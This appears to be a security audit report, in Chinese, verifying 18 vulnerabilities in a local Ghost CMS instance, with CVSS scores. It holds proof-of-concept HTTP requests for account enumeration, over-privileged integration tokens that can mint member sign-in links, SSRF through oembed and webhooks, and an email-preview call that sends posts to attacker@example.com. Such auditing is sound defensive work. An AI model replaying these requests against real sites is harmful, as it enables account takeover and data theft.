# Ghost 已验证漏洞报告

## 范围与说明

- 项目：Ghost 本地源码运行环境
- 运行方式：`yarn dev:legacy`
- 验证时间：2026-04-01
- 验证目标：对前期静态审计中高风险问题做运行态复现，仅记录已成功验证的问题
- 说明：以下结论基于本地开发环境、真实 HTTP 请求、真实业务状态变更和本地 mock 接收结果

## 已验证漏洞清单

| 编号 | 风险等级 | 漏洞标题 | 关键接口 |
|---|---|---|---|
| V-01 | 中 | 后台密码重置接口存在账户枚举 | `POST /ghost/api/admin/authentication/password_reset/` |
| V-02 | 中 | 已认证后台用户邮箱枚举 | `GET /ghost/api/admin/users/email/:email/` |
| V-03 | 高 | 邮件预览接口可向攻击者邮箱外发文章内容 | `POST /ghost/api/admin/email_previews/posts/:id/` |
| V-04 | 高 | `integration token` 可读取后台页面数据 | `GET /ghost/api/admin/pages/` |
| V-05 | 高 | `integration token` 可创建并发布页面 | `POST /ghost/api/admin/pages/` |
| V-06 | 高 | `integration token` 可删除页面 | `DELETE /ghost/api/admin/pages/:id/` |
| V-07 | 高 | `integration token` 可读取 newsletter 配置 | `GET /ghost/api/admin/newsletters/` |
| V-08 | 高 | `integration token` 可创建 newsletter | `POST /ghost/api/admin/newsletters/` |
| V-09 | 高 | `integration token` 可读取并修改 tier 配置 | `GET /ghost/api/admin/tiers/` / `PUT /ghost/api/admin/tiers/:id/` |
| V-10 | 高 | `integration token` 可读取并创建 offer | `GET /ghost/api/admin/offers/` / `POST /ghost/api/admin/offers/` |
| V-11 | 高 | `integration token` 可读取敏感运营数据与所有者邮箱 | `GET /ghost/api/admin/explore` |
| V-12 | 高 | `integration token` 可为任意 member 生成登录 magic link | `GET /ghost/api/admin/members/:id/signin_urls` |
| V-13 | 中 | 开发环境下 `oembed` 可抓取本机资源 | `GET /ghost/api/admin/oembed` |
| V-14 | 高 | webhook 可指向本机并被 Ghost 实际 POST 触发 | `POST /ghost/api/admin/webhooks` |
| V-15 | 高 | `/members/api/session` 会返回可复用的 member identity token | `GET /members/api/session` |
| V-16 | 中 | 返回的 identity token 可直接驱动其他 member API | `POST /members/api/member/offers/` |
| V-17 | 中 | `uuid + key` 可无登录读取 member newsletter 偏好 | `GET /members/api/member/newsletters` |
| V-18 | 高 | `uuid + key` 可无登录修改 member newsletter/通知偏好 | `PUT /members/api/member/newsletters` |

## 验证证据

### V-01 后台密码重置接口存在账户枚举

- 请求 payload：
```http
POST /ghost/api/admin/authentication/password_reset/ HTTP/1.1
Content-Type: application/json

{"password_reset":[{"email":"research-owner@example.com"}]}
```
```http
POST /ghost/api/admin/authentication/password_reset/ HTTP/1.1
Content-Type: application/json

{"password_reset":[{"email":"not-exists-local@example.com"}]}
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"password_reset":[{"message":"Check your email for further instructions."}]}
```
```http
HTTP/1.1 404 Not Found
{"errors":[{"message":"User not found."}]}
```
- 证明理由：
  - 同一接口仅因邮箱是否存在而产生稳定的 `200/404` 差异。
  - 这说明攻击者可以无登录枚举后台账户存在性。

### V-02 已认证后台用户邮箱枚举

- 请求 payload：
```http
GET /ghost/api/admin/users/email/research-owner@example.com/ HTTP/1.1
Cookie: ghost-admin-api-session=...
```
```http
GET /ghost/api/admin/users/email/not-exists-local@example.com/ HTTP/1.1
Cookie: ghost-admin-api-session=...
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"users":[{"email":"research-owner@example.com","id":"69cc8d93e06174413b2d817c","name":"Research Owner"}]}
```
```http
HTTP/1.1 404 Not Found
{"errors":[{"message":"User not found"}]}
```
- 证明理由：
  - 响应差异不仅暴露邮箱是否存在，还回显真实用户对象。
  - 这属于已认证环境下的后台账户枚举。

### V-03 邮件预览接口可向攻击者邮箱外发文章内容

- 请求 payload：
```http
POST /ghost/api/admin/email_previews/posts/0000000099e79afdf5ed8d4f/ HTTP/1.1
Content-Type: application/json
Cookie: ghost-admin-api-session=...

{"emails":["attacker@example.com"]}
```
- 实际响应：
```http
HTTP/1.1 204 No Content
```
Mock 收到的关键请求：
```json
{
  "method": "POST",
  "path": "/v3/mg.local.test/messages",
  "body": "...to=attacker@example.com...subject=[TEST] ... html=... text=..."
}
```
- 证明理由：
  - Ghost 返回 `204` 后，Mailgun mock 实际收到完整邮件发送请求。
  - 请求体中包含目标邮箱、标题、HTML 和纯文本正文，证明这不是前端假动作，而是真实服务端外发。

### V-04 `integration token` 可读取后台页面数据

- 请求 payload：
```http
GET /ghost/api/admin/pages/ HTTP/1.1
Authorization: Ghost <integration-jwt>
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"pages":[],"meta":{"pagination":{"page":1,"limit":15,"pages":1,"total":0}}}
```
- 证明理由：
  - `integration token` 本不应具备后台内容管理读权限。
  - 返回 `200` 且成功进入页面资源读取链路，说明授权边界已被放宽。

### V-05 `integration token` 可创建并发布页面

- 请求 payload：
```http
POST /ghost/api/admin/pages/ HTTP/1.1
Authorization: Ghost <integration-jwt>
Content-Type: application/json

{"pages":[{"title":"integration-token-poc","status":"published","lexical":"{\"root\":{\"children\":[...]}}"}]}
```
- 实际响应：
```http
HTTP/1.1 201 Created
{"pages":[{"id":"69ccc7b948b8f92107c3a36b","slug":"integration-token-poc","status":"published","url":"http://localhost:2368/integration-token-poc/"}]}
```
- 证明理由：
  - 响应中直接返回新页面 ID、`published` 状态和公开 URL。
  - 这证明 integration token 不只是“能请求接口”，而是已经真正获得内容发布能力。

### V-06 `integration token` 可删除页面

- 请求 payload：
```http
DELETE /ghost/api/admin/pages/69ccc7b948b8f92107c3a36b/ HTTP/1.1
Authorization: Ghost <integration-jwt>
```
- 实际响应：
```http
HTTP/1.1 204 No Content
```
后续验证：
```http
GET /ghost/api/admin/pages/?filter=slug:integration-token-poc HTTP/1.1
Cookie: ghost-admin-api-session=...
```
```http
HTTP/1.1 200 OK
{"pages":[]}
```
- 证明理由：
  - 删除接口返回 `204` 后，按 slug 重新查询为空。
  - 证明 integration token 具有真实内容删除能力，而不是仅通过了鉴权前半段。

### V-07 `integration token` 可读取 newsletter 配置

- 请求 payload：
```http
GET /ghost/api/admin/newsletters/ HTTP/1.1
Authorization: Ghost <integration-jwt>
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"newsletters":[{"id":"00000000496d3ab08db8b87d","name":"Handcrafted questioner"}]}
```
- 证明理由：
  - 成功读取到真实 newsletter 配置对象。
  - 说明集成凭证已越过仅限集成同步/调用的最小权限边界。

### V-08 `integration token` 可创建 newsletter

- 请求 payload：
```http
POST /ghost/api/admin/newsletters/ HTTP/1.1
Authorization: Ghost <integration-jwt>
Content-Type: application/json

{"newsletters":[{"name":"Integration Token POC","description":"created by integration token","status":"active","sender_reply_to":"newsletter"}]}
```
- 实际响应：
```http
HTTP/1.1 201 Created
{"newsletters":[{"id":"69ccc81548b8f92107c3a36f","name":"Integration Token POC","status":"active"}]}
```
- 证明理由：
  - 返回新 newsletter 的持久化 ID 与 `active` 状态。
  - 这证明 integration token 可以写入运营邮件配置。

### V-09 `integration token` 可读取并修改 tier 配置

- 请求 payload：
```http
GET /ghost/api/admin/tiers/ HTTP/1.1
Authorization: Ghost <integration-jwt>
```
```http
PUT /ghost/api/admin/tiers/00000000fb69af947b236466/ HTTP/1.1
Authorization: Ghost <integration-jwt>
Content-Type: application/json

{"tiers":[{"name":"Bronze","description":"Bronze tier member","trial_days":14,"visibility":"public"}]}
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"tiers":[{"id":"00000000fb69af947b236466","name":"Bronze","trial_days":14}]}
```
- 证明理由：
  - 响应中明确回显了被改写后的 `trial_days=14`。
  - 说明 integration token 能真实修改计费策略，而非只具备读取权限。

### V-10 `integration token` 可读取并创建 offer

- 请求 payload：
```http
GET /ghost/api/admin/offers/ HTTP/1.1
Authorization: Ghost <integration-jwt>
```
```http
POST /ghost/api/admin/offers/ HTTP/1.1
Authorization: Ghost <integration-jwt>
Content-Type: application/json

{"offers":[{"name":"Integration Token Offer POC","code":"integration-token-offer-poc","display_title":"Integration Token Offer POC","display_description":"created by integration token","type":"percent","amount":15,"cadence":"month","duration":"once","status":"active","redemption_type":"signup","tier":{"id":"00000000fb69af947b236466","name":"Bronze"}}]}
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"offers":[{"id":"69ccd16348b8f92107c3a37e","name":"Integration Token Offer POC","code":"integration-token-offer-poc","status":"active"}]}
```
- 证明理由：
  - 创建请求返回真实 offer ID，说明优惠策略被持久化成功。
  - 这证明 integration token 能直接操作营销和价格激励逻辑。

### V-11 `integration token` 可读取敏感运营数据与所有者邮箱

- 请求 payload：
```http
GET /ghost/api/admin/explore HTTP/1.1
Authorization: Ghost <integration-jwt>
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"explore":{"total_members":1001,"mrr_stats":{"data":[...]},"owner_email":"research-owner@example.com"}}
```
- 证明理由：
  - 响应中直接包含 `owner_email`、`total_members` 和整段 `mrr_stats`。
  - 这些都不是普通集成最小权限所需数据，属于高价值经营情报暴露。

### V-12 `integration token` 可为任意 member 生成登录 magic link

- 请求 payload：
```http
GET /ghost/api/admin/members/00000000cf0be14705418f4a/signin_urls/ HTTP/1.1
Authorization: Ghost <integration-jwt>
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"member_signin_urls":[{"member_id":"00000000cf0be14705418f4a","url":"http://localhost:2368/members/?token=xaXyMzql74plcvfIdSzREqRFvReV5G-H&action=signin"}]}
```
- 证明理由：
  - 响应直接返回目标 member 的可用登录链接。
  - 这意味着 integration token 已经具备账户接管所需的核心能力，不是间接风险。

### V-13 开发环境下 `oembed` 可抓取本机资源

- 请求 payload：
```http
GET /ghost/api/admin/oembed?url=http%3A%2F%2F127.0.0.1%3A2368%2F&type=bookmark HTTP/1.1
Cookie: ghost-admin-api-session=...
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"version":"1.0","type":"bookmark","url":"http://127.0.0.1:2368/","metadata":{"url":"http://localhost:2368/","title":"Ghost Research Lab","description":"Thoughts, stories and ideas.","author":"Research Owner"}}
```
- 证明理由：
  - 目标 URL 是 `127.0.0.1`，而响应里回来了本机 Ghost 首页的真实元数据。
  - 这证明当前开发环境下服务端确实发起了 localhost 抓取请求。

### V-14 webhook 可指向本机并被 Ghost 实际 POST 触发

- 请求 payload：
```http
POST /ghost/api/admin/webhooks HTTP/1.1
Cookie: ghost-admin-api-session=...
Content-Type: application/json

{"webhooks":[{"event":"page.added","target_url":"http://127.0.0.1:8026/webhook-poc","secret":"webhook-poc-secret","integration_id":"69ccc79848b8f92107c3a365"}]}
```
随后触发事件：
```http
POST /ghost/api/admin/pages/ HTTP/1.1
Cookie: ghost-admin-api-session=...
Content-Type: application/json

{"pages":[{"title":"webhook-ssrf-poc","status":"draft","lexical":"{\"root\":{\"children\":[...]}}"}]}
```
- 实际响应：
```http
HTTP/1.1 201 Created
{"webhooks":[{"id":"69ccd34b48b8f92107c3a382","target_url":"http://127.0.0.1:8026/webhook-poc","event":"page.added"}]}
```
```json
{
  "method": "POST",
  "path": "/webhook-poc",
  "headers": {
    "content_type": "application/json",
    "x_ghost_signature": "sha256=..., t=..."
  }
}
```
- 证明理由：
  - webhook 配置成功后，Ghost 在业务事件触发时实际向本机 `127.0.0.1:8026` 发起了服务端 POST。
  - mock 收到的 `POST /webhook-poc` 和 `X-Ghost-Signature` 证明这是完整出站回调链路，不是静态推断。

### V-15 `/members/api/session` 会返回可复用的 member identity token

- 请求 payload：
```http
GET /members/api/session HTTP/1.1
Cookie: ghost-members-ssr=...
```
- 实际响应：
```http
HTTP/1.1 200 OK
eyJhbGciOiJSUzUxMiIsInR5cCI6IkpXVCIsImtpZCI6InBjZjVsLUVJTzVRUGpGOC16cWc4ZnJGcnU0WG1Hcng1alMyUkFHeV8zaGcifQ...
```
匿名对照：
```http
HTTP/1.1 204 No Content
```
- 证明理由：
  - 登录态下返回的是可单独复用的 JWT 字符串，而不是仅供前端展示的资料字段。
  - 匿名态与登录态的差异说明该接口专门承担“session -> bearer token”转换职责。

### V-16 返回的 identity token 可直接驱动其他 member API

- 请求 payload：
```http
POST /members/api/member/offers/ HTTP/1.1
Content-Type: application/json

{"identity":"<token-from-/members/api/session>"}
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"offers":[]}
```
- 证明理由：
  - 关键点不在于返回空数组，而在于请求成功通过鉴权并执行了 member offers 查询逻辑。
  - 这证明 `V-15` 返回的 identity token 具有真实 API 驱动能力。

### V-17 `uuid + key` 可无登录读取 member newsletter 偏好

- 请求 payload：
```http
GET /members/api/member/newsletters?uuid=380a54d7-7815-4907-8f90-1560f4a776f7&key=f9ca87bf96d5fa67f473f00c0c472388a61d5ed7447d11ff0d40af08d41d66a7 HTTP/1.1
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"uuid":"380a54d7-7815-4907-8f90-1560f4a776f7","email":"hermanstrosin243679@example.com","name":"Herman Strosin","newsletters":[{"id":"00000000496d3ab08db8b87d","name":"Handcrafted questioner"}],"enable_comment_notifications":true,"status":"free"}
```
- 证明理由：
  - 无需 member session，仅凭 URL 中的 `uuid + key` 即成功读取到了 member 邮箱和偏好。
  - 这证明该链接属于真实“持有即授权”读面。

### V-18 `uuid + key` 可无登录修改 member newsletter/通知偏好

- 请求 payload：
```http
PUT /members/api/member/newsletters?uuid=380a54d7-7815-4907-8f90-1560f4a776f7&key=f9ca87bf96d5fa67f473f00c0c472388a61d5ed7447d11ff0d40af08d41d66a7 HTTP/1.1
Content-Type: application/json

{"enable_comment_notifications":false}
```
- 实际响应：
```http
HTTP/1.1 200 OK
{"uuid":"380a54d7-7815-4907-8f90-1560f4a776f7","email":"hermanstrosin243679@example.com","enable_comment_notifications":false,"status":"free"}
```
- 证明理由：
  - 响应中直接回显了被修改后的 `enable_comment_notifications=false`。
  - 这证明 `uuid + key` 不只是读权限，而是可以直接写入 member 偏好。

## CVSS 3.1 评分

### 评分前提

- `integration token` 相关问题统一按 `PR:L` 评分。
  - 原因：需要有效集成凭证，但不应等价于完整管理员权限。
- 已登录 `member session` 相关问题统一按 `PR:L` 评分。
  - 原因：需要普通 member 身份，不需要后台权限。
- `uuid + key` 持有式链接问题统一按 `PR:N + AC:H` 评分。
  - 原因：接口请求时不要求登录，但利用前提是攻击者必须先获得有效链接参数。
- `oembed` 的 SSRF 评分基于本次已验证的本地开发环境。
  - 原因：当前运行环境明确允许抓取 localhost；若换成生产环境，环境风险和最终优先级可能不同。
- `V-16` 是 `V-15` 的利用链证明。
  - 原因：它不是独立根因漏洞，如需单独管理可继承 `V-15` 的评分。

### CVSS 汇总表

| 编号 | CVSS 3.1 | 向量 |
|---|---:|---|
| V-01 | 5.3 Medium | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| V-02 | 4.3 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N` |
| V-03 | 6.5 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| V-04 | 6.5 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| V-05 | 7.1 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L` |
| V-06 | 8.1 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H` |
| V-07 | 4.3 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N` |
| V-08 | 7.1 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L` |
| V-09 | 7.6 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:L` |
| V-10 | 7.6 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:L` |
| V-11 | 6.5 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| V-12 | 8.4 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L` |
| V-13 | 4.3 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N` |
| V-14 | 8.8 High | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| V-15 | 5.4 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N` |
| V-16 | 5.4 Medium | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N` |
| V-17 | 3.7 Low | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| V-18 | 3.7 Low | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N` |

### 逐项评分理由

#### V-01 后台密码重置接口存在账户枚举

- CVSS：`5.3 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`
- 评分理由：
  - `AV:N`：可通过远程 HTTP 请求直接利用。
  - `AC:L`：只需替换邮箱参数并观察响应。
  - `PR:N`：无需登录。
  - `UI:N`：无需受害者交互。
  - `S:U`：影响不跨越 Ghost 之外的安全边界。
  - `C:L`：泄露邮箱是否存在，属于低等级敏感信息泄露。
  - `I:N`：不修改数据。
  - `A:N`：不直接影响服务可用性。

#### V-02 已认证后台用户邮箱枚举

- CVSS：`4.3 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`
- 评分理由：
  - `AV:N`：远程接口。
  - `AC:L`：更换邮箱即可验证存在性。
  - `PR:L`：需要一个已认证后台身份。
  - `UI:N`：不需要其他用户参与。
  - `S:U`：影响局限于 Ghost 自身。
  - `C:L`：泄露后台用户存在性和基础信息。
  - `I:N`：无数据修改。
  - `A:N`：无可用性影响。

#### V-03 邮件预览接口可向攻击者邮箱外发文章内容

- CVSS：`6.5 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- 评分理由：
  - `AV:N`：远程接口。
  - `AC:L`：拿到后台权限后直接调用即可。
  - `PR:L`：需要后台已认证身份。
  - `UI:N`：不需要受害者点击。
  - `S:U`：影响在 Ghost 内容域内。
  - `C:H`：可直接外传文章正文、邮件 HTML、文本内容等高价值数据。
  - `I:N`：不直接改内容。
  - `A:N`：不直接影响服务可用性。

#### V-04 `integration token` 可读取后台页面数据

- CVSS：`6.5 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- 评分理由：
  - `AV:N`：远程调用。
  - `AC:L`：有 token 即可直接读取。
  - `PR:L`：只需 integration token。
  - `UI:N`：无用户交互。
  - `S:U`：影响不越出 Ghost 应用。
  - `C:H`：可读取后台页面内容，可能包含草稿与未公开内容。
  - `I:N`：只读。
  - `A:N`：不影响可用性。

#### V-05 `integration token` 可创建并发布页面

- CVSS：`7.1 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L`
- 评分理由：
  - `AV:N`：远程调用。
  - `AC:L`：构造合法 JSON 即可。
  - `PR:L`：只需 integration token。
  - `UI:N`：无用户参与。
  - `S:U`：影响在 Ghost 内容域内。
  - `C:N`：该动作本身不是读敏感信息。
  - `I:H`：可直接发布新页面，强烈影响公开内容真实性。
  - `A:L`：会影响内容链路，但不构成整体服务瘫痪。

#### V-06 `integration token` 可删除页面

- CVSS：`8.1 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`
- 评分理由：
  - `AV:N`：远程调用。
  - `AC:L`：知道页面 ID 即可删除，且可先通过读接口枚举。
  - `PR:L`：只需 integration token。
  - `UI:N`：无受害者参与。
  - `S:U`：影响仍在 Ghost 自身。
  - `C:N`：不是保密性问题。
  - `I:H`：可破坏内容完整性。
  - `A:H`：关键页面被删除会直接影响业务路径与站点可用内容。

#### V-07 `integration token` 可读取 newsletter 配置

- CVSS：`4.3 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`
- 评分理由：
  - `AV:N`：远程。
  - `AC:L`：直接读接口。
  - `PR:L`：需要 integration token。
  - `UI:N`：无交互。
  - `S:U`：影响在 Ghost 运营域内。
  - `C:L`：会泄露邮件运营配置，但通常低于全文内容或财务数据。
  - `I:N`：只读。
  - `A:N`：不影响可用性。

#### V-08 `integration token` 可创建 newsletter

- CVSS：`7.1 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L`
- 评分理由：
  - `AV:N`：远程接口。
  - `AC:L`：请求体简单。
  - `PR:L`：只需 integration token。
  - `UI:N`：无需其他人参与。
  - `S:U`：影响在 Ghost 邮件运营域内。
  - `C:N`：不是读取问题。
  - `I:H`：可新增或篡改运营邮件配置。
  - `A:L`：影响运营面，但不直接让系统宕机。

#### V-09 `integration token` 可读取并修改 tier 配置

- CVSS：`7.6 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:L`
- 评分理由：
  - `AV:N`：远程。
  - `AC:L`：读写均为直接调用。
  - `PR:L`：只需 integration token。
  - `UI:N`：无交互。
  - `S:U`：影响在 Ghost 计费域内。
  - `C:L`：泄露 tier 与试用策略。
  - `I:H`：可直接修改价格相关业务配置。
  - `A:L`：会干扰订阅链路，但不直接导致服务不可达。

#### V-10 `integration token` 可读取并创建 offer

- CVSS：`7.6 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:L`
- 评分理由：
  - `AV:N`：远程。
  - `AC:L`：读写都直接可达。
  - `PR:L`：只需 integration token。
  - `UI:N`：无交互。
  - `S:U`：影响在 Ghost 优惠/营销域内。
  - `C:L`：可读取现有优惠策略。
  - `I:H`：可直接创建新优惠，影响计费与营销完整性。
  - `A:L`：影响业务逻辑，但不直接瘫痪应用。

#### V-11 `integration token` 可读取敏感运营数据与所有者邮箱

- CVSS：`6.5 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- 评分理由：
  - `AV:N`：远程。
  - `AC:L`：直接请求即可。
  - `PR:L`：只需 integration token。
  - `UI:N`：无交互。
  - `S:U`：影响在 Ghost 业务域内。
  - `C:H`：泄露 `owner_email`、`total_members`、`mrr_stats` 等高价值经营情报。
  - `I:N`：不直接修改数据。
  - `A:N`：不影响可用性。

#### V-12 `integration token` 可为任意 member 生成登录 magic link

- CVSS：`8.4 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L`
- 评分理由：
  - `AV:N`：远程。
  - `AC:L`：请求 member ID 即可，复杂度低。
  - `PR:L`：只需 integration token。
  - `UI:N`：攻击者自己即可使用生成的链接，不需要受害者点击。
  - `S:U`：影响仍在 Ghost member 账户体系内。
  - `C:H`：可读取目标 member 的账户与订阅信息。
  - `I:H`：可冒充目标 member 执行操作。
  - `A:L`：会干扰账户正常使用，但通常不导致站点不可用。

#### V-13 开发环境下 `oembed` 可抓取本机资源

- CVSS：`4.3 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`
- 评分理由：
  - `AV:N`：远程后台接口。
  - `AC:L`：只需把 `url` 指向本机地址。
  - `PR:L`：需要后台已认证身份。
  - `UI:N`：无交互。
  - `S:U`：本次验证仍局限于 Ghost 本机环境。
  - `C:L`：已验证可读取本机站点元数据；当前未证明读到更高敏感服务。
  - `I:N`：无写入。
  - `A:N`：当前验证未体现可用性影响。

#### V-14 webhook 可指向本机并被 Ghost 实际 POST 触发

- CVSS：`8.8 High`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`
- 评分理由：
  - `AV:N`：远程配置接口。
  - `AC:L`：创建 webhook 后触发普通业务事件即可。
  - `PR:L`：需要后台低权限配置能力。
  - `UI:N`：不需要受害者操作。
  - `S:U`：从 CVSS 建模上仍按 Ghost 服务端出站能力处理。
  - `C:H`：可把事件 payload 长期发往攻击者或内部地址。
  - `I:H`：可向内部 HTTP 服务发签名 POST，请求伪造价值高。
  - `A:H`：可对内部目标造成持续请求压力或业务异常。

#### V-15 `/members/api/session` 会返回可复用的 member identity token

- CVSS：`5.4 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N`
- 评分理由：
  - `AV:N`：远程接口。
  - `AC:L`：只要有有效 member session 即可。
  - `PR:L`：需要普通 member 登录态。
  - `UI:N`：无额外交互。
  - `S:U`：影响仍在 member 域内。
  - `C:L`：返回的是高价值 bearer token，但默认仅绑定当前 member。
  - `I:L`：token 可进一步驱动 member 写接口。
  - `A:N`：不直接影响可用性。

#### V-16 返回的 identity token 可直接驱动其他 member API

- CVSS：`5.4 Medium`
- 向量：`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N`
- 评分理由：
  - 该问题本质上是 `V-15` 的利用链证明，不是新的根因漏洞。
  - 若单独管理，评分继承 `V-15`：
    - `AV:N`：远程调用。
    - `AC:L`：直接把 token 放入请求体。
    - `PR:L`：token 来源于已登录 member。
    - `UI:N`：无额外交互。
    - `S:U`：影响仍在 member 域内。
    - `C:L` / `I:L`：能访问和调用后续 member 接口。
    - `A:N`：不直接影响可用性。

#### V-17 `uuid + key` 可无登录读取 member newsletter 偏好

- CVSS：`3.7 Low`
- 向量：`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N`
- 评分理由：
  - `AV:N`：远程调用。
  - `AC:H`：需要先获得有效 `uuid + key`，不是任意请求即可。
  - `PR:N`：请求时无需登录。
  - `UI:N`：不需要受害者在利用时交互。
  - `S:U`：影响在 Ghost member 偏好域内。
  - `C:L`：可读取邮箱、newsletter 偏好和通知状态。
  - `I:N`：只读。
  - `A:N`：不影响可用性。

#### V-18 `uuid + key` 可无登录修改 member newsletter/通知偏好

- CVSS：`3.7 Low`
- 向量：`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N`
- 评分理由：
  - `AV:N`：远程调用。
  - `AC:H`：需要事先获得有效 `uuid + key`。
  - `PR:N`：接口本身不要求登录。
  - `UI:N`：无需受害者当前参与。
  - `S:U`：影响仍在 member 偏好域内。
  - `C:N`：该动作本身不以读取为主。
  - `I:L`：可以修改通知与 newsletter 偏好，但通常不涉及账户主身份或支付状态。
  - `A:N`：不影响服务可用性。

## 详细验证结果

### V-01 后台密码重置接口存在账户枚举

- 接口：`POST /ghost/api/admin/authentication/password_reset/`
- 验证方式：
  - 对存在邮箱 `research-owner@example.com` 发起请求
  - 对不存在邮箱 `not-exists-local@example.com` 发起请求
- 结果：
  - 存在邮箱返回 `200`
  - 不存在邮箱返回 `404 User not found`
- 结论：存在明确响应差异，可用于账户枚举

### V-02 已认证后台用户邮箱枚举

- 接口：`GET /ghost/api/admin/users/email/:email/`
- 验证方式：
  - 使用有效后台 session
  - 分别查询存在与不存在邮箱
- 结果：
  - 存在邮箱返回 `200` 且回显完整用户对象
  - 不存在邮箱返回 `404`
- 结论：已认证用户可直接枚举后台账户邮箱

### V-03 邮件预览接口可向攻击者邮箱外发文章内容

- 接口：`POST /ghost/api/admin/email_previews/posts/:id/`
- 验证方式：
  - 使用后台 session 调用接口
  - 目标邮箱填写攻击者控制邮箱
  - 检查本地 Mailgun mock 日志
- 结果：
  - 接口返回 `204`
  - mock 实际收到完整测试邮件
  - 邮件内容包含 `to`、`subject`、`html`、`text` 等完整数据
- 结论：后台凭证泄露后，可直接借该接口把文章内容外发到攻击者邮箱

### V-04 `integration token` 可读取后台页面数据

- 接口：`GET /ghost/api/admin/pages/`
- 验证方式：
  - 使用自建 custom integration 的 Admin API key 生成 JWT
- 结果：
  - 返回 `200`
  - 成功获取后台页面列表
- 结论：`integration token` 权限超出“集成访问”最小范围

### V-05 `integration token` 可创建并发布页面

- 接口：`POST /ghost/api/admin/pages/`
- 验证方式：
  - 使用同一 integration token 创建新页面并设为 `published`
- 结果：
  - 返回 `201`
  - 成功创建并发布页面 `integration-token-poc`
- 结论：`integration token` 具备直接内容发布能力

### V-06 `integration token` 可删除页面

- 接口：`DELETE /ghost/api/admin/pages/:id/`
- 验证方式：
  - 使用同一 integration token 删除前述创建的 PoC 页面
- 结果：
  - 返回 `204`
  - 后续按 `slug` 查询页面为空
- 结论：`integration token` 具备直接内容删除能力

### V-07 `integration token` 可读取 newsletter 配置

- 接口：`GET /ghost/api/admin/newsletters/`
- 结果：
  - 返回 `200`
  - 成功读取所有 newsletter 配置
- 结论：可读取运营邮件资产

### V-08 `integration token` 可创建 newsletter

- 接口：`POST /ghost/api/admin/newsletters/`
- 结果：
  - 返回 `201`
  - 成功创建 `Integration Token POC`
- 处置：
  - 已将 PoC newsletter 改为 `archived`
- 结论：`integration token` 可直接修改运营配置面

### V-09 `integration token` 可读取并修改 tier 配置

- 接口：
  - `GET /ghost/api/admin/tiers/`
  - `PUT /ghost/api/admin/tiers/:id/`
- 验证方式：
  - 读取 tiers
  - 修改 `Bronze` 的 `trial_days`
- 结果：
  - 读取返回 `200`
  - 修改返回 `200`
  - `trial_days` 从 `0` 改为 `14`
- 处置：
  - 已恢复为 `0`
- 结论：`integration token` 可直接影响定价与试用策略

### V-10 `integration token` 可读取并创建 offer

- 接口：
  - `GET /ghost/api/admin/offers/`
  - `POST /ghost/api/admin/offers/`
- 结果：
  - 读取返回 `200`
